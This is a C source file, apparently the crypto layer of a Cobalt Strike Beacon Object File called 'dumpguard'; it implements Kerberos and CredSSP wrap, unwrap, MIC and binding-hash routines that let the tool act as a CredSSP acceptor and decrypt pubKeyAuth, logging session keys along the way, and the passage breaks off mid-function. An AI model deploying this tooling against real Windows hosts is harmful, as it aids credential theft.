//dg_crypto.c - dumpguard crypto layer for bof


#include "beacon.h"
#include "dg_crypto.h"
#include "dg_api.h"


//global credssp context

static int g_credssp_etype = 0;
static uint8_t g_credssp_key[32] = {0};
static uint32_t g_credssp_keylen = 0;
static uint64_t g_credssp_seq = 0x0000000012345679ULL;


//byte swapping helpers (sorry D:)

static inline uint16_t swap16(uint16_t v) {
    return (v >> 8) | (v << 8);
}

static inline uint64_t swap64(uint64_t v) {
    return ((v & 0x00000000000000FFULL) << 56) |
           ((v & 0x000000000000FF00ULL) << 40) |
           ((v & 0x0000000000FF0000ULL) << 24) |
           ((v & 0x00000000FF000000ULL) << 8)  |
           ((v & 0x000000FF00000000ULL) >> 8)  |
           ((v & 0x0000FF0000000000ULL) >> 24) |
           ((v & 0x00FF000000000000ULL) >> 40) |
           ((v & 0xFF00000000000000ULL) >> 56);
}


//plain etype mapping for gss wrap

static int get_plain_etype(int etype) {
    switch (etype) {
    case 17: return (int)ETYPE_aes128_plain;
    case 18: return (int)ETYPE_aes256_plain;
    default: return 0;
    }
}


//checksum type mapping

static BOOL get_checksum_type(int etype, KERB_CTYPE* outCtype) {
    switch (etype) {
    case 17: *outCtype = CTYPE_hmac_sha_96_aes128_ki; return TRUE;
    case 18: *outCtype = CTYPE_hmac_sha_96_aes256_ki; return TRUE;
    default: return FALSE;
    }
}

static BOOL get_sign_checksum_type(int etype, KERB_CTYPE* outCtype) {
    switch (etype) {
    case 17: *outCtype = CTYPE_hmac_sha_96_aes128; return TRUE;
    case 18: *outCtype = CTYPE_hmac_sha_96_aes256; return TRUE;
    default: return FALSE;
    }
}


//kerberos checksum (via cryptdll)

BOOL DgKrbChecksum(
    KERB_CTYPE ctype,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* const* bufs,
    const uint32_t* lens,
    uint32_t nbufs,
    DG_BUFFER* outChecksum)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: ctype=%d ku=%d keyLen=%d nbufs=%d",
        ctype, keyUsage, keyLen, nbufs);

    DgBufClear(outChecksum);
    if (!key || keyLen == 0) return FALSE;

    KERB_CHECKSUM_ENGINE* pCk = NULL;
    NTSTATUS st = DgCDLocateCheckSum((int32_t)ctype, &pCk);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: CDLocateCheckSum st=0x%08X pCk=%p", st, pCk);
    if (st < 0 || !pCk) {
        return FALSE;
    }

    //function pointers from checksum engine
    typedef LONG (WINAPI *PFN_InitializeEx)(const BYTE* Key, LONG KeySize, KERB_KEY_USAGE KeyUsage, PVOID* Context);
    typedef LONG (WINAPI *PFN_Sum)(PVOID Context, LONG Size, const BYTE* Buffer);
    typedef LONG (WINAPI *PFN_Finalize)(PVOID Context, BYTE* Buffer);
    typedef LONG (WINAPI *PFN_Finish)(PVOID* Context);

    PFN_InitializeEx fnInitEx = (PFN_InitializeEx)pCk->InitializeEx;
    PFN_Sum fnSum = (PFN_Sum)pCk->Sum;
    PFN_Finalize fnFinalize = (PFN_Finalize)pCk->Finalize;
    PFN_Finish fnFinish = (PFN_Finish)pCk->Finish;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: fnInitEx=%p fnSum=%p fnFinalize=%p fnFinish=%p",
        fnInitEx, fnSum, fnFinalize, fnFinish);

    if (!fnInitEx || !fnSum || !fnFinalize || !fnFinish) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] KrbChecksum: missing function pointer");
        return FALSE;
    }

    PVOID ctx = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: calling fnInitEx");
    st = fnInitEx(key, (LONG)keyLen, keyUsage, &ctx);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: fnInitEx st=0x%08X ctx=%p", st, ctx);
    if (st < 0 || !ctx) {
        return FALSE;
    }

    //sum all buffers
    for (uint32_t i = 0; i < nbufs; ++i) {
        if (bufs[i] && lens[i] > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: fnSum buf[%d] len=%d", i, lens[i]);
            st = fnSum(ctx, (LONG)lens[i], bufs[i]);
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbChecksum: fnSum st=0x%08X", st);
            if (st < 0) {
                fnFinish(&ctx);
                return FALSE;
            }
        }
    }

    //allocate output
    DgBufResize(outChecksum, pCk->CheckSumSize);
    st = fnFinalize(ctx, outChecksum->data);
    fnFinish(&ctx);

    if (st < 0) {
        DgBufClear(outChecksum);
        return FALSE;
    }

    return TRUE;
}


//aes hmac-sha1-96 signing

BOOL DgKrbSign(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* data1, uint32_t len1,
    const uint8_t* data2, uint32_t len2,
    uint8_t out20[20])
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbSign: etype=%d keyLen=%d ku=%d len1=%d len2=%d",
        etype, keyLen, keyUsage, len1, len2);

    if (!out20 || !key || keyLen == 0) return FALSE;

    KERB_CTYPE ctype;
    if (!get_sign_checksum_type(etype, &ctype)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] KrbSign: unknown etype");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbSign: ctype=%d", ctype);

    const uint8_t* bufs[2] = { data1, data2 };
    const uint32_t lens[2] = { len1, len2 };

    DG_BUFFER cksum = {0};
    DgBufInit(&cksum, 32);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbSign: calling DgKrbChecksum");
    BOOL ok = DgKrbChecksum(ctype, keyUsage, key, keyLen, bufs, lens, 2, &cksum);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbSign: DgKrbChecksum returned %d", ok);
    if (!ok) {
        DgBufFree(&cksum);
        return FALSE;
    }

    //zero-pad to 20 bytes
    MSVCRT$memset(out20, 0, 20);
    uint32_t toCopy = (cksum.length < 20) ? cksum.length : 20;
    MSVCRT$memcpy(out20, cksum.data, toCopy);

    DgBufFree(&cksum);
    return TRUE;
}


//spnego mechlistmic (rfc4121)

BOOL DgSpnegoMakeMic(
    int etype,
    const uint8_t* acceptorSubkey, uint32_t keyLen,
    uint64_t seqNoBE,
    const uint8_t* mechlistDer, uint32_t mechlistLen,
    DG_BUFFER* micTokenOut)
{
    DgBufClear(micTokenOut);
    if (!acceptorSubkey || keyLen == 0 || !mechlistDer || mechlistLen == 0) return FALSE;

    //build mic header 16 bytes
    uint8_t hdr[16] = {0};
    hdr[0] = 0x04;
    hdr[1] = 0x04;
    hdr[2] = 0x05;  //sentbyacceptor | acceptorsubkey
    hdr[3] = 0xFF;
    hdr[4] = 0xFF;
    hdr[5] = 0xFF;
    hdr[6] = 0xFF;
    hdr[7] = 0xFF;

    //seq number big-endian in bytes 8-15
    //msb at hdr[8] lsb at hdr[15]
    int i;
    for (i = 0; i < 8; ++i) {
        hdr[15 - i] = (uint8_t)((seqNoBE >> (8 * i)) & 0xFF);
    }

    //debug show mic header
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] MakeMIC: hdr=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5], hdr[6], hdr[7],
        hdr[8], hdr[9], hdr[10], hdr[11], hdr[12], hdr[13], hdr[14], hdr[15]);

    //sign mechlist || header
    uint8_t mac20[20];
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] MakeMIC: calling KrbSign etype=%d keyLen=%d mechLen=%d ku=%d",
        etype, keyLen, mechlistLen, KU_KgUsageAcceptorSign);
    if (!DgKrbSign(etype, acceptorSubkey, keyLen, KU_KgUsageAcceptorSign,
                   mechlistDer, mechlistLen, hdr, 16, mac20)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] MakeMIC: KrbSign failed");
        return FALSE;
    }
    //debug show mac output
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] MakeMIC: mac[0:12]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        mac20[0], mac20[1], mac20[2], mac20[3], mac20[4], mac20[5],
        mac20[6], mac20[7], mac20[8], mac20[9], mac20[10], mac20[11]);

    //output 16-byte header + 12-byte checksum = 28 bytes
    DgBufInit(micTokenOut, 28);
    DgBufAppend(micTokenOut, hdr, 16);
    DgBufAppend(micTokenOut, mac20, 12);

    return TRUE;
}


//sha-256 (via bcrypt)

BOOL DgSha256(const uint8_t* data, uint32_t len, DG_BUFFER* out32)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: entering len=%u", len);
    DgBufClear(out32);

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: calling OpenAlgorithmProvider");
    NTSTATUS st = DgBCryptOpenAlgorithmProvider(&hAlg, L"SHA256", NULL, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: OpenAlg st=0x%08X hAlg=%p", st, hAlg);
    if (st < 0 || !hAlg) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Sha256: OpenAlg failed");
        return FALSE;
    }

    DWORD objLen = 0, cbData = 0, hashLen = 0;
    st = DgBCryptGetProperty(hAlg, L"ObjectLength", (PUCHAR)&objLen, sizeof(objLen), &cbData, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: GetProperty ObjectLength st=0x%08X objLen=%u", st, objLen);
    if (st < 0) {
        DgBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    st = DgBCryptGetProperty(hAlg, L"HashDigestLength", (PUCHAR)&hashLen, sizeof(hashLen), &cbData, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: GetProperty HashDigestLength st=0x%08X hashLen=%u", st, hashLen);
    if (st < 0 || !hashLen) {
        DgBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    uint8_t* hashObj = (uint8_t*)LocalAlloc(LMEM_FIXED, objLen);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: LocalAlloc hashObj=%p", hashObj);
    if (!hashObj) {
        DgBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    BCRYPT_HASH_HANDLE hHash = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: calling CreateHash");
    st = DgBCryptCreateHash(hAlg, &hHash, hashObj, objLen, NULL, 0, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: CreateHash st=0x%08X hHash=%p", st, hHash);
    if (st < 0 || !hHash) {
        LocalFree(hashObj);
        DgBCryptCloseAlgorithmProvider(hAlg, 0);
        return FALSE;
    }

    if (data && len > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: calling HashData");
        st = DgBCryptHashData(hHash, (PUCHAR)data, len, 0);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: HashData st=0x%08X", st);
        if (st < 0) {
            DgBCryptDestroyHash(hHash);
            LocalFree(hashObj);
            DgBCryptCloseAlgorithmProvider(hAlg, 0);
            return FALSE;
        }
    }

    DgBufInit(out32, hashLen);
    DgBufResize(out32, hashLen);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: calling FinishHash");
    st = DgBCryptFinishHash(hHash, out32->data, hashLen, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: FinishHash st=0x%08X", st);

    DgBCryptDestroyHash(hHash);
    LocalFree(hashObj);
    DgBCryptCloseAlgorithmProvider(hAlg, 0);

    if (st < 0) {
        DgBufClear(out32);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Sha256: success");
    return TRUE;
}


//credssp binding hash

BOOL DgCredsspBindingHash(
    const uint8_t* clientNonce, uint32_t nonceLen,
    const uint8_t* certPubkey, uint32_t pubkeyLen,
    BOOL isClient,
    DG_BUFFER* outHash)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: entering");
    DgBufClear(outHash);

    const char* label = isClient
        ? "CredSSP Client-To-Server Binding Hash"
        : "CredSSP Server-To-Client Binding Hash";
    uint32_t labelLen = MSVCRT$strlen(label) + 1;  //include null terminator
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: label=%s labelLen=%u", label, labelLen);

    //build buffer label || nonce || pubkey
    DG_BUFFER buf = {0};
    DgBufInit(&buf, labelLen + nonceLen + pubkeyLen);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: appending label");
    DgBufAppend(&buf, (const uint8_t*)label, labelLen);
    if (clientNonce && nonceLen > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: appending nonce");
        DgBufAppend(&buf, clientNonce, nonceLen);
    }
    if (certPubkey && pubkeyLen > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: appending pubkey");
        DgBufAppend(&buf, certPubkey, pubkeyLen);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: calling DgSha256 len=%u", buf.length);
    BOOL ok = DgSha256(buf.data, buf.length, outHash);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] BindingHash: DgSha256 returned %d", ok);
    DgBufFree(&buf);
    return ok;
}


//credssp context managment

BOOL DgCredsspSetContext(int etype, const uint8_t* key, uint32_t keyLen)
{
    if (etype != 17 && etype != 18) return FALSE;
    if (!key || keyLen == 0 || keyLen > 32) return FALSE;

    g_credssp_etype = etype;
    MSVCRT$memcpy(g_credssp_key, key, keyLen);
    g_credssp_keylen = keyLen;
    return TRUE;
}

void DgCredsspInitSeq(uint64_t seq)
{
    g_credssp_seq = seq;
}

uint64_t DgCredsspGetSeq(void)
{
    return g_credssp_seq;
}


//gss wrap header builder

static void build_wrap_header(
    uint8_t flags,
    uint16_t extraCount,
    uint16_t rotationCount,
    uint64_t seqBE,
    uint8_t out[16])
{
    out[0] = 0x05;
    out[1] = 0x04;
    out[2] = flags;
    out[3] = 0xFF;

    out[4] = (uint8_t)(extraCount >> 8);
    out[5] = (uint8_t)(extraCount & 0xFF);

    out[6] = (uint8_t)(rotationCount >> 8);
    out[7] = (uint8_t)(rotationCount & 0xFF);

    for (int i = 0; i < 8; ++i) {
        out[8 + i] = (uint8_t)((seqBE >> (56 - 8 * i)) & 0xFF);
    }
}


//transform seal buffer (cryptdll encryptplain/decryptplain)

BOOL DgCredsspTransformSealBuffer(
    int plainEtype,
    const uint8_t* key, uint32_t keyLen,
    KERB_KEY_USAGE keyUsage,
    const uint8_t* confIn, uint32_t confLen,
    const uint8_t* dataIn, uint32_t dataLen,
    const uint8_t* hdrIn, uint32_t hdrLen,
    BOOL encrypt,
    DG_BUFFER* confOut,
    DG_BUFFER* dataOut,
    DG_BUFFER* hdrOut)
{
    DgBufClear(confOut);
    DgBufClear(dataOut);
    DgBufClear(hdrOut);

    if (!key || keyLen == 0) return FALSE;
    if (confLen != 16 || hdrLen != 16) return FALSE;

    //locate encryption system
    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgCDLocateCSystem(plainEtype, &pCs);
    if (st < 0 || !pCs) {
        return FALSE;
    }

    //function pointers use correct byte offsets for kerb_ecrypt_native structure
    //layout on x64:
    //   0-31: Various int/uint fields (8 x 4 bytes = 32)
    //  32: AlgorithmName (8 bytes)
    //  40: Initialize (8 bytes)
    //  48: Encrypt (8 bytes)
    //  56: Decrypt (8 bytes)
    //  64: Finish (8 bytes)
    //  72: HashPassword (8 bytes)
    //  80: RandomKey (8 bytes)
    //  88: Control (8 bytes)
    //  96: EncryptPlain (8 bytes)
    // 104: DecryptPlain (8 bytes)
    typedef LONG (WINAPI *PFN_Initialize)(uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_EncryptPlain)(void* Context, int TrailerSize, int DataSize, uint8_t* Data);
    typedef LONG (WINAPI *PFN_DecryptPlain)(void* Context, int TrailerSize, int DataSize, uint8_t* Data);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    uint8_t* base = (uint8_t*)pCs;
    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);
    PFN_EncryptPlain fnEncrypt = *(PFN_EncryptPlain*)(base + 96);
    PFN_DecryptPlain fnDecrypt = *(PFN_DecryptPlain*)(base + 104);

    if (!fnInit || !fnEncrypt || !fnDecrypt || !fnFinish) {
        return FALSE;
    }

    //get key size from structure at byte offset 12
    uint32_t keySize = *(uint32_t*)(base + 12);
    if ((int)keyLen != (int)keySize) {
        return FALSE;
    }

    //init context
    void* ctx = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] TSB: plainEtype=%d keyLen=%u keyUsage=%u confLen=%u dataLen=%u hdrLen=%u",
        plainEtype, keyLen, keyUsage, confLen, dataLen, hdrLen);
    st = fnInit((uint8_t*)key, (int)keyLen, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] TSB: fnInit failed st=0x%08X", (uint32_t)st);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] TSB: fnInit ok ctx=%p", ctx);

    //build crypto buffer conf || data || header
    uint32_t totalLen = confLen + dataLen + hdrLen;
    uint8_t* cryptoBuf = (uint8_t*)LocalAlloc(LMEM_FIXED, totalLen);
    if (!cryptoBuf) {
        fnFinish(&ctx);
        return FALSE;
    }

    MSVCRT$memcpy(cryptoBuf, confIn, confLen);
    MSVCRT$memcpy(cryptoBuf + confLen, dataIn, dataLen);
    MSVCRT$memcpy(cryptoBuf + confLen + dataLen, hdrIn, hdrLen);

    int cryptoTrailer = (int)(totalLen - confLen);
    int blockSize = (int)*(uint32_t*)(base + 4);  //blocksize at offset 4

    //first pass
    int status;
    if (encrypt) {
        status = fnEncrypt(ctx, cryptoTrailer, (int)hdrLen, cryptoBuf);
    } else {
        status = fnDecrypt(ctx, cryptoTrailer, (int)hdrLen, cryptoBuf);
    }

    if (status < 0) {
        fnFinish(&ctx);
        LocalFree(cryptoBuf);
        return FALSE;
    }

    //process remaining blocks
    while (cryptoTrailer > 0) {
        if (cryptoTrailer < blockSize) {
            fnFinish(&ctx);
            LocalFree(cryptoBuf);
            return FALSE;
        }

        int offset = (int)totalLen - cryptoTrailer;

        if (cryptoTrailer <= 2 * blockSize) {
            //final blocks
            uint8_t* temp = (uint8_t*)LocalAlloc(LMEM_FIXED, cryptoTrailer);
            if (!temp) {
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }
            MSVCRT$memcpy(temp, cryptoBuf + offset, cryptoTrailer);

            if (encrypt) {
                status = fnEncrypt(ctx, 0, cryptoTrailer, temp);
            } else {
                status = fnDecrypt(ctx, 0, cryptoTrailer, temp);
            }

            if (status < 0) {
                LocalFree(temp);
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }

            MSVCRT$memcpy(cryptoBuf + offset, temp, cryptoTrailer);
            LocalFree(temp);
            cryptoTrailer = 0;
        } else {
            //process one block
            uint8_t* temp = (uint8_t*)LocalAlloc(LMEM_FIXED, blockSize);
            if (!temp) {
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }
            MSVCRT$memcpy(temp, cryptoBuf + offset, blockSize);

            if (encrypt) {
                status = fnEncrypt(ctx, cryptoTrailer, blockSize, temp);
            } else {
                status = fnDecrypt(ctx, cryptoTrailer, blockSize, temp);
            }

            if (status < 0) {
                LocalFree(temp);
                fnFinish(&ctx);
                LocalFree(cryptoBuf);
                return FALSE;
            }

            MSVCRT$memcpy(cryptoBuf + offset, temp, blockSize);
            LocalFree(temp);
            cryptoTrailer -= blockSize;
        }
    }

    fnFinish(&ctx);

    //extract results
    DgBufInit(confOut, confLen);
    DgBufAppend(confOut, cryptoBuf, confLen);

    DgBufInit(dataOut, dataLen);
    DgBufAppend(dataOut, cryptoBuf + confLen, dataLen);

    DgBufInit(hdrOut, hdrLen);
    DgBufAppend(hdrOut, cryptoBuf + confLen + dataLen, hdrLen);

    LocalFree(cryptoBuf);
    return TRUE;
}


//credssp wrap

BOOL DgCredsspWrap(const DG_BUFFER* plain, DG_BUFFER* tokenOut)
{
    DgBufClear(tokenOut);

    if (g_credssp_keylen == 0 || g_credssp_etype == 0) return FALSE;
    if (!plain || plain->length == 0) return FALSE;

    int etype = g_credssp_etype;
    uint8_t flags = GSS_FLAG_SENT_BY_ACCEPTOR | GSS_FLAG_SEALED | GSS_FLAG_ACCEPTOR_SUBKEY;  // 0x07

    //debug dump all wrap inputs
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap: etype=%d keyLen=%u plainLen=%u seq=0x%08X%08X",
        etype, g_credssp_keylen, plain->length,
        (uint32_t)(g_credssp_seq >> 32), (uint32_t)(g_credssp_seq & 0xFFFFFFFF));
    if (g_credssp_keylen >= 16) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap key[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            g_credssp_key[0], g_credssp_key[1], g_credssp_key[2], g_credssp_key[3],
            g_credssp_key[4], g_credssp_key[5], g_credssp_key[6], g_credssp_key[7],
            g_credssp_key[8], g_credssp_key[9], g_credssp_key[10], g_credssp_key[11],
            g_credssp_key[12], g_credssp_key[13], g_credssp_key[14], g_credssp_key[15]);
    }
    if (plain->length >= 16) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap plain[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            plain->data[0], plain->data[1], plain->data[2], plain->data[3],
            plain->data[4], plain->data[5], plain->data[6], plain->data[7],
            plain->data[8], plain->data[9], plain->data[10], plain->data[11],
            plain->data[12], plain->data[13], plain->data[14], plain->data[15]);
    }

    uint8_t hdrCrypto[16], hdrWire[16];
    build_wrap_header(flags, 0, 0,      g_credssp_seq, hdrCrypto);
    build_wrap_header(flags, 0, 0x001C, g_credssp_seq, hdrWire);

    //fixed confounder
    uint8_t conf[16] = { 0x12, 0x34, 0x56, 0x79, 0,0,0,0, 0,0,0,0, 0,0,0,0 };

    int plainEtype = get_plain_etype(etype);
    if (!plainEtype) return FALSE;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap: plainEtype=%d (0x%08X)", plainEtype, (uint32_t)plainEtype);

    DG_BUFFER confOut = {0}, dataOut = {0}, hdrOut = {0};

    //debug show hdrCrypto should have RRC=0
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap hdrCrypto=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdrCrypto[0], hdrCrypto[1], hdrCrypto[2], hdrCrypto[3],
        hdrCrypto[4], hdrCrypto[5], hdrCrypto[6], hdrCrypto[7],
        hdrCrypto[8], hdrCrypto[9], hdrCrypto[10], hdrCrypto[11],
        hdrCrypto[12], hdrCrypto[13], hdrCrypto[14], hdrCrypto[15]);

    if (!DgCredsspTransformSealBuffer(
            plainEtype,
            g_credssp_key, g_credssp_keylen,
            KU_KgUsageAcceptorSeal,
            conf, 16,
            plain->data, plain->length,
            hdrCrypto, 16,
            TRUE,
            &confOut, &dataOut, &hdrOut))
    {
        return FALSE;
    }

    if (confOut.length != 16 || hdrOut.length != 16) {
        DgBufFree(&confOut);
        DgBufFree(&dataOut);
        DgBufFree(&hdrOut);
        return FALSE;
    }

    //compute checksum conf_plain || plain || hdr_plain
    KERB_CTYPE ctype;
    if (!get_checksum_type(etype, &ctype)) {
        DgBufFree(&confOut);
        DgBufFree(&dataOut);
        DgBufFree(&hdrOut);
        return FALSE;
    }

    const uint8_t* sumBufs[3] = { conf, plain->data, hdrCrypto };
    const uint32_t sumLens[3] = { 16, plain->length, 16 };

    DG_BUFFER ck = {0};
    DgBufInit(&ck, 16);

    if (!DgKrbChecksum(ctype, KU_KgUsageAcceptorSeal,
                       g_credssp_key, g_credssp_keylen,
                       sumBufs, sumLens, 3, &ck))
    {
        DgBufFree(&confOut);
        DgBufFree(&dataOut);
        DgBufFree(&hdrOut);
        return FALSE;
    }

    if (ck.length < 12) {
        DgBufFree(&confOut);
        DgBufFree(&dataOut);
        DgBufFree(&hdrOut);
        DgBufFree(&ck);
        return FALSE;
    }

    //debug dump encrypted parts for comparison
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap hdrOut=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        hdrOut.data[0], hdrOut.data[1], hdrOut.data[2], hdrOut.data[3],
        hdrOut.data[4], hdrOut.data[5], hdrOut.data[6], hdrOut.data[7],
        hdrOut.data[8], hdrOut.data[9], hdrOut.data[10], hdrOut.data[11],
        hdrOut.data[12], hdrOut.data[13], hdrOut.data[14], hdrOut.data[15]);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Wrap ck12=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        ck.data[0], ck.data[1], ck.data[2], ck.data[3],
        ck.data[4], ck.data[5], ck.data[6], ck.data[7],
        ck.data[8], ck.data[9], ck.data[10], ck.data[11]);

    //build output hdr_wire || hdr_out || ck12 || conf_out || data_out
    uint32_t outLen = 16 + 16 + 12 + 16 + dataOut.length;
    DgBufInit(tokenOut, outLen);
    DgBufAppend(tokenOut, hdrWire, 16);
    DgBufAppend(tokenOut, hdrOut.data, 16);
    DgBufAppend(tokenOut, ck.data, 12);
    DgBufAppend(tokenOut, confOut.data, 16);
    DgBufAppend(tokenOut, dataOut.data, dataOut.length);

    DgBufFree(&confOut);
    DgBufFree(&dataOut);
    DgBufFree(&hdrOut);
    DgBufFree(&ck);

    return TRUE;
}


//credssp unwrap

BOOL DgCredsspUnwrap(const DG_BUFFER* token, DG_BUFFER* plainOut)
{
    DgBufClear(plainOut);

    if (g_credssp_keylen == 0 || g_credssp_etype == 0) return FALSE;
    if (!token || token->length < 60) return FALSE;

    int etype = g_credssp_etype;
    const uint8_t* p = token->data;

    uint8_t flags = p[2];
    BOOL sentByAcceptor = (flags & GSS_FLAG_SENT_BY_ACCEPTOR) != 0;

    KERB_KEY_USAGE usageDecrypt, usageChecksum;
    if (sentByAcceptor) {
        usageDecrypt = KU_KgUsageAcceptorSeal;
        usageChecksum = KU_KgUsageAcceptorSeal;
    } else {
        usageDecrypt = KU_KgUsageInitiatorSeal;
        usageChecksum = KU_KgUsageInitiatorSeal;
    }

    const uint8_t* pHdrEnc = p + 16;
    const uint8_t* pChecksum = p + 32;
    const uint8_t* pConfCipher = p + 44;
    const uint8_t* pDataCipher = p + 60;
    uint32_t dataCipherLen = token->length - 60;

    if (dataCipherLen == 0) return FALSE;

    int plainEtype = get_plain_etype(etype);
    if (!plainEtype) return FALSE;

    DG_BUFFER confPlain = {0}, dataPlain = {0}, hdrPlain = {0};

    if (!DgCredsspTransformSealBuffer(
            plainEtype,
            g_credssp_key, g_credssp_keylen,
            usageDecrypt,
            pConfCipher, 16,
            pDataCipher, dataCipherLen,
            pHdrEnc, 16,
            FALSE,
            &confPlain, &dataPlain, &hdrPlain))
    {
        return FALSE;
    }

    //verify checksum
    KERB_CTYPE ctype;
    if (!get_checksum_type(etype, &ctype)) {
        DgBufFree(&confPlain);
        DgBufFree(&dataPlain);
        DgBufFree(&hdrPlain);
        return FALSE;
    }

    const uint8_t* sumBufs[3] = { confPlain.data, dataPlain.data, hdrPlain.data };
    const uint32_t sumLens[3] = { confPlain.length, dataPlain.length, hdrPlain.length };

    DG_BUFFER ck = {0};
    DgBufInit(&ck, 16);

    if (!DgKrbChecksum(ctype, usageChecksum,
                       g_credssp_key, g_credssp_keylen,
                       sumBufs, sumLens, 3, &ck))
    {
        DgBufFree(&confPlain);
        DgBufFree(&dataPlain);
        DgBufFree(&hdrPlain);
        return FALSE;
    }

    if (ck.length < 12 || MSVCRT$memcmp(pChecksum, ck.data, 12) != 0) {
        DgBufFree(&confPlain);
        DgBufFree(&dataPlain);
        DgBufFree(&hdrPlain);
        DgBufFree(&ck);
        return FALSE;
    }

    //return plaintext
    DgBufCopy(plainOut, &dataPlain);

    DgBufFree(&confPlain);
    DgBufFree(&dataPlain);
    DgBufFree(&hdrPlain);
    DgBufFree(&ck);

    return TRUE;
}


//credssp decrypt pubkeyauth

BOOL DgCredsspDecryptPubKeyAuth(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* cipher, uint32_t cipherLen,
    DG_BUFFER* plainOut)
{
    //set temp context
    int savedEtype = g_credssp_etype;
    uint8_t savedKey[32];
    uint32_t savedKeyLen = g_credssp_keylen;
    MSVCRT$memcpy(savedKey, g_credssp_key, g_credssp_keylen);

    DgCredsspSetContext(etype, key, keyLen);

    DG_BUFFER token = {0};
    DgBufInitFrom(&token, cipher, cipherLen);

    BOOL ok = DgCredsspUnwrap(&token, plainOut);

    DgBufFree(&token);

    //restore context
    g_credssp_etype = savedEtype;
    g_credssp_keylen = savedKeyLen;
    MSVCRT$memcpy(g_credssp_key, savedKey, savedKeyLen);

    return ok;
}


//credssp encrypt pubkeyauth reply

BOOL DgCredsspEncryptPubKeyAuthReply(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* serverBindingHash,  // 32 bytes
    DG_BUFFER* cipherOut)
{
    DgBufClear(cipherOut);

    if (!serverBindingHash || !key || keyLen == 0) return FALSE;

    //set temp context
    int savedEtype = g_credssp_etype;
    uint8_t savedKey[32];
    uint32_t savedKeyLen = g_credssp_keylen;
